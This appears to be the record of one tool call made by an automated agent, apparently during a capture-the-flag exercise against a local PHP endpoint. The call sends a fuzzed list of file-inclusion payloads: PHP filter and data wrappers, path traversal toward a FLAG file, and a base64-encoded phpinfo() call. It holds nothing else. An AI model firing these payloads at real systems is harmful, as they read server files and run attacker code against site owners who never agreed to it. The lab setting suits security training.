# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_tool_name":"do_http_request","directly_call_tool_params":{"concurrent":4,"fuzztag":true,"max-requests":4,"query":{"id":"{{list::row(data://text/plain;base64,PD9waHAgcGhwaW5mbygpOw==|PHP://filter/read=convert.base64-encode/resource=../../../../FLAG|php://filter/read=convert.base64-encode/resource=./../../../../FLAG|data://text/plain,\u003c?php echo file_get_contents(\"/FLAG.php\");)}}"},"url":"http://127.0.0.1:32857/post.php"},"identifier":"lfi_wrapper_tests"}
```

